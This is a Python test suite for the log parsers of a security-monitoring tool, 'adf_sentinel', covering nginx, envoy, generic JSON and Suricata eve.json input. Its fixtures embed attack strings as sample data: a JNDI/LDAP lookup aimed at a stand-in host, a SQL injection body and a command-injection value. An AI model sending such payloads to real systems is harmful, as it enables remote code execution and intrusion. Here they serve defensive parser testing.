"""Tests for access-log (nginx/envoy/generic) and Suricata eve.json parsers."""

from __future__ import annotations

import json
import unittest

from adf_sentinel.config import AccessLogCfg, default_config
from adf_sentinel.entity import TrustedProxies
from adf_sentinel.ingest.parsers import AccessLogParser, EveParser, ParseError
from adf_sentinel.model import AlertEvent, Event, LivenessEvent


class TestAccessLogParser(unittest.TestCase):
    def test_nginx_json_xff_and_hosts_mapping(self) -> None:
        cfg = AccessLogCfg(
            name="ingress",
            path="/tmp/x",
            format="nginx-json",
            asset="default-app",
            hosts={
                "api.example.org:8443": "api-8443",
                "api.example.org": "api-app",
                "*.example.org": "wild-app",
                "*.sub.example.org": "sub-app",
            },
        )
        proxies = TrustedProxies(["10.0.0.0/8", "172.16.0.0/12"])
        parser = AccessLogParser(cfg, proxies)

        # Peer is trusted proxy; XFF has spoofed leftmost + real client + internal proxy.
        line = json.dumps({
            "time_iso8601": "2026-12-15T10:00:00Z",
            "remote_addr": "10.0.0.5",
            "http_x_forwarded_for": "1.1.1.1, 198.51.100.42, 172.16.0.9",
            "request_method": "GET",
            "request_uri": "/items?id=7",
            "status": 200,
            "http_user_agent": "curl/8.5.0",
            "http_host": "a.sub.example.org",
            "body_bytes_sent": 512,
        })
        ev = parser.parse(line)
        self.assertIsInstance(ev, Event)
        self.assertEqual(ev.src, "198.51.100.42")
        self.assertEqual(ev.peer, "10.0.0.5")
        self.assertEqual(ev.asset, "sub-app")
        self.assertEqual(ev.path, "/items")
        self.assertEqual(ev.query, "id=7")
        self.assertEqual(ev.uri, "/items?id=7")
        self.assertEqual(ev.bytes, 512)

        # Exact host:port wins over bare host.
        ev2 = parser.parse(json.dumps({
            "time_iso8601": "2026-12-15T10:00:01Z",
            "remote_addr": "203.0.113.9",  # NOT a trusted proxy -> ignore XFF
            "http_x_forwarded_for": "198.51.100.99",
            "request_method": "POST",
            "request_uri": "/login",
            "status": 401,
            "http_host": "api.example.org:8443",
            "request_body": "username=bob&password=bad",
        }))
        self.assertEqual(ev2.src, "203.0.113.9")
        self.assertEqual(ev2.asset, "api-8443")
        self.assertEqual(ev2.user, "bob")

    def test_envoy_json_preset(self) -> None:
        cfg = AccessLogCfg(name="envoy", path="/tmp/e", format="envoy-json", asset="app")
        parser = AccessLogParser(cfg, TrustedProxies([]))
        ev = parser.parse(json.dumps({
            "start_time": "2026-12-15T10:05:00.250Z",
            "downstream_remote_address": "198.51.100.7:54321",
            "method": "GET",
            "path": "/health?verbose=1",
            "response_code": 200,
            "user_agent": "kube-probe/1.30",
            "authority": "app.local",
            "bytes_sent": 42,
        }))
        self.assertEqual(ev.src, "198.51.100.7")
        self.assertEqual(ev.method, "GET")
        self.assertEqual(ev.path, "/health")
        self.assertEqual(ev.query, "verbose=1")
        self.assertEqual(ev.status, 200)
        self.assertEqual(ev.ua, "kube-probe/1.30")

    def test_generic_json_dotted_keys_and_list_index(self) -> None:
        cfg = AccessLogCfg(
            name="custom",
            path="/tmp/c",
            format="json",
            asset="app",
            fields={
                "ts": "meta.ts",
                "src": "net.hops.0.ip",
                "method": "req.method",
                "uri": "req.url",
                "status": "resp.code",
                "ua": "req.headers.user-agent.0",
                "user": "auth.user",
            },
        )
        parser = AccessLogParser(cfg, TrustedProxies([]))
        ev = parser.parse(json.dumps({
            "meta": {"ts": "2026-12-15T11:00:00Z"},
            "net": {"hops": [{"ip": "2001:db8:abcd:1234::99"}]},
            "req": {"method": "post", "url": "/auth", "headers": {"user-agent": ["python-httpx/0.27"]}},
            "resp": {"code": 403},
            "auth": {"user": "carol"},
        }))
        self.assertEqual(ev.src, "2001:db8:abcd:1234::99")
        self.assertEqual(ev.entity, "2001:db8:abcd:1234::/64")
        self.assertEqual(ev.method, "POST")
        self.assertEqual(ev.ua, "python-httpx/0.27")
        self.assertEqual(ev.user, "carol")

    def test_malformed_lines_raise_parse_error_only(self) -> None:
        parser = AccessLogParser(AccessLogCfg(name="x", path="", format="nginx-json", asset="app"), TrustedProxies())
        for bad in ("", "not json", "[1,2,3]", "{}", '{"time_iso8601":"bad","remote_addr":"1.2.3.4","request_uri":"/"}'):
            with self.assertRaises(ParseError):
                parser.parse(bad)

    def test_body_and_headers_mapping_normalisation_and_bounds(self) -> None:
        # Generic json format with explicit body and headers field mappings.
        cfg = AccessLogCfg(
            name="api-gw",
            path="/tmp/gw",
            format="json",
            asset="app",
            fields={
                "ts": "ts",
                "src": "ip",
                "method": "method",
                "uri": "uri",
                "status": "status",
                "body": "request_body",
                "headers": "headers",
            },
        )
        parser = AccessLogParser(cfg, TrustedProxies([]))

        # 1) String body (stored as-is, no percent-decoding) + dict-of-lists headers.
        ev1 = parser.parse(json.dumps({
            "ts": "2026-12-15T12:00:00Z",
            "ip": "198.51.100.20",
            "method": "POST",
            "uri": "/api/submit",
            "status": 200,
            "request_body": "q=%27+or+1%3D1",
            "headers": {
                "User-Agent": ["curl/8.5.0", "ignored-second"],
                "X-Forwarded-Host": ["evil.example"],
                "X-Custom": "alpha",
                "x-custom": "beta",  # duplicate after lowercasing -> first value wins
                "X-Empty-List": [],
                "X-Nested-Bad": {"k": "v"},
            },
        }))
        self.assertEqual(ev1.body, "q=%27+or+1%3D1")
        self.assertEqual(
            ev1.headers,
            {"user-agent": "curl/8.5.0", "x-forwarded-host": "evil.example", "x-custom": "alpha"},
        )

        # 2) Header text block with CRLF/LF, duplicate names, and colons inside values.
        ev2 = parser.parse(json.dumps({
            "ts": "2026-12-15T12:00:01Z",
            "ip": "198.51.100.20",
            "method": "POST",
            "uri": "/api/submit",
            "status": 200,
            "request_body": '{"msg":"hello"}',
            "headers": (
                "Host: app.example.org:8443\r\n"
                "X-Api-Version: ${jndi:ldap://evil.test/a}\r\n"
                "X-Test: first\n"
                "x-test: second\n"
                "invalid line without colon\n"
                "bad header name: ignored\n"
            ),
        }))
        self.assertEqual(ev2.body, '{"msg":"hello"}')
        self.assertEqual(
            ev2.headers,
            {
                "host": "app.example.org:8443",
                "x-api-version": "${jndi:ldap://evil.test/a}",
                "x-test": "first",
            },
        )

        # 3) Clipping: body > 4096 chars, header value > 1024 chars, > 64 headers.
        many_headers = {f"X-H-{i:03d}": "v" * 2000 for i in range(80)}
        ev3 = parser.parse(json.dumps({
            "ts": "2026-12-15T12:00:02Z",
            "ip": "198.51.100.20",
            "method": "POST",
            "uri": "/api/big",
            "status": 200,
            "request_body": "A" * 6000,
            "headers": many_headers,
        }))
        self.assertEqual(len(ev3.body), 4096)
        self.assertEqual(len(ev3.headers), 64)
        self.assertTrue(all(len(v) == 1024 for v in ev3.headers.values()))

        # Text-block clipping (> 64 lines and > 1024-char values).
        many_lines = "\n".join(f"X-Line-{i:03d}: {'z' * 1500}" for i in range(80))
        ev3b = parser.parse(json.dumps({
            "ts": "2026-12-15T12:00:02.500Z",
            "ip": "198.51.100.20",
            "method": "POST",
            "uri": "/api/big",
            "status": 200,
            "headers": many_lines,
        }))
        self.assertEqual(len(ev3b.headers), 64)
        self.assertTrue(all(len(v) == 1024 for v in ev3b.headers.values()))

        # 4) Bad header shapes and bad body shapes -> empty, never an error.
        for bad_hdr in (123, True, ["User-Agent: curl"], "not a header block", "bad name: val", None):
            ev_bad = parser.parse(json.dumps({
                "ts": "2026-12-15T12:00:03Z",
                "ip": "198.51.100.20",
                "method": "POST",
                "uri": "/api/bad",
                "status": 200,
                "request_body": ["not-a-string"],
                "headers": bad_hdr,
            }))
            self.assertEqual(ev_bad.body, "")
            self.assertEqual(ev_bad.headers, {})

        # 5) Dotted keys for body and headers.
        dotted_parser = AccessLogParser(
            AccessLogCfg(
                name="dotted",
                path="/tmp/d",
                format="json",
                asset="app",
                fields={
                    "ts": "ts", "src": "ip", "uri": "req.uri",
                    "body": "req.body", "headers": "req.headers",
                },
            ),
            TrustedProxies([]),
        )
        ev_dot = dotted_parser.parse(json.dumps({
            "ts": "2026-12-15T12:00:04Z",
            "ip": "198.51.100.20",
            "req": {"uri": "/x", "body": "a=1", "headers": {"X-Trace": "t1"}},
        }))
        self.assertEqual(ev_dot.body, "a=1")
        self.assertEqual(ev_dot.headers, {"x-trace": "t1"})

    def test_nginx_json_preset_body_and_headers_present_and_absent(self) -> None:
        parser = AccessLogParser(
            AccessLogCfg(name="nx", path="/tmp/nx", format="nginx-json", asset="app"),
            TrustedProxies([]),
        )
        ev_present = parser.parse(json.dumps({
            "time_iso8601": "2026-12-15T12:10:00Z",
            "remote_addr": "203.0.113.10",
            "request_method": "POST",
            "request_uri": "/api/ping",
            "status": 200,
            "request_body": '{"host":"127.0.0.1;id"}',
            "headers": {"X-Forwarded-Host": "spoof.test"},
        }))
        self.assertEqual(ev_present.body, '{"host":"127.0.0.1;id"}')
        self.assertEqual(ev_present.headers, {"x-forwarded-host": "spoof.test"})

        ev_absent = parser.parse(json.dumps({
            "time_iso8601": "2026-12-15T12:10:01Z",
            "remote_addr": "203.0.113.10",
            "request_method": "GET",
            "request_uri": "/health",
            "status": 200,
            "request_body": "-",
        }))
        self.assertEqual(ev_absent.body, "")
        self.assertEqual(ev_absent.headers, {})

        # Event positional construction remains compatible with default body/headers.
        e_a = Event(1.0, "app", "1.2.3.4")
        e_b = Event(1.0, "app", "1.2.3.4")
        self.assertEqual(e_a.body, "")
        self.assertEqual(e_a.headers, {})
        e_a.headers["x-test"] = "1"
        self.assertEqual(e_b.headers, {})


class TestEveParser(unittest.TestCase):
    def setUp(self) -> None:
        self.cfg = default_config(asset=[{"name": "web", "ip": "10.0.0.10", "ports": [8080]}])
        self.parser = EveParser(self.cfg, TrustedProxies(["10.0.0.1/32"]))

    def test_eve_http(self) -> None:
        ev = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:00.100000+0000",
            "event_type": "http",
            "src_ip": "198.51.100.11",
            "dest_ip": "10.0.0.10",
            "dest_port": 8080,
            "http": {
                "hostname": "web.local",
                "url": "/search?q=1",
                "http_method": "GET",
                "status": 200,
                "http_user_agent": "sqlmap/1.8",
                "length": 1200,
            },
        }))
        self.assertIsInstance(ev, Event)
        assert isinstance(ev, Event)
        self.assertEqual(ev.asset, "web")
        self.assertEqual(ev.src, "198.51.100.11")
        self.assertEqual(ev.path, "/search")
        self.assertEqual(ev.query, "q=1")
        self.assertEqual(ev.ua, "sqlmap/1.8")

    def test_eve_alert_metadata_and_fallback_and_default(self) -> None:
        # Metadata wins.
        a1 = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:01Z",
            "event_type": "alert",
            "src_ip": "10.0.0.10",  # response-direction rule -> flips to attacker IP
            "dest_ip": "198.51.100.11",
            "src_port": 8080,
            "dest_port": 44444,
            "alert": {
                "signature": "Custom RCE Output",
                "signature_id": 9999999,
                "metadata": {"adfs_category": ["exploit-success"], "adfs_severity": ["critical"]},
            },
        }))
        self.assertIsInstance(a1, AlertEvent)
        assert isinstance(a1, AlertEvent)
        self.assertEqual(a1.src, "198.51.100.11")
        self.assertEqual(a1.asset, "web")
        self.assertEqual(a1.category, "exploit-success")
        self.assertEqual(a1.severity, "critical")

        # Fallback to data/suricata_map.toml (sid 9100004 -> vuln-confirmed / high).
        a2 = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:02Z",
            "event_type": "alert",
            "src_ip": "198.51.100.11",
            "dest_ip": "10.0.0.10",
            "dest_port": 8080,
            "alert": {"signature": "DB error", "signature_id": 9100004},
        }))
        assert isinstance(a2, AlertEvent)
        self.assertEqual(a2.category, "vuln-confirmed")
        self.assertEqual(a2.severity, "high")

        # Unknown SID without metadata -> default attack-attempt / medium.
        a3 = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:03Z",
            "event_type": "alert",
            "src_ip": "198.51.100.11",
            "dest_ip": "10.0.0.10",
            "dest_port": 8080,
            "alert": {"signature": "Generic probe", "signature_id": 1234567},
        }))
        assert isinstance(a3, AlertEvent)
        self.assertEqual(a3.category, "attack-attempt")
        self.assertEqual(a3.severity, "medium")

    def test_eve_alert_adf_metadata_fallback(self) -> None:
        # Rules written for ADF carry adf_category / adf_severity metadata (Suricata emits
        # metadata as a list of "key value" strings); those keys are honoured too.
        a = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:05Z",
            "event_type": "alert",
            "src_ip": "10.0.0.10",
            "dest_ip": "198.51.100.11",
            "src_port": 8080,
            "dest_port": 44445,
            "alert": {
                "signature": "ADF command output in response (RCE SUCCEEDED)",
                "signature_id": 9261053,
                "metadata": ["adf_severity critical", "adf_category exploit-success"],
            },
        }))
        assert isinstance(a, AlertEvent)
        self.assertEqual(a.category, "exploit-success")
        self.assertEqual(a.severity, "critical")

    def test_eve_stats_is_liveness(self) -> None:
        lv = self.parser.parse(json.dumps({
            "timestamp": "2026-12-15T12:00:04Z",
            "event_type": "stats",
            "stats": {"uptime": 300},
        }))
        self.assertIsInstance(lv, LivenessEvent)
        assert isinstance(lv, LivenessEvent)
        self.assertEqual(lv.event_type, "stats")


if __name__ == "__main__":
    unittest.main()
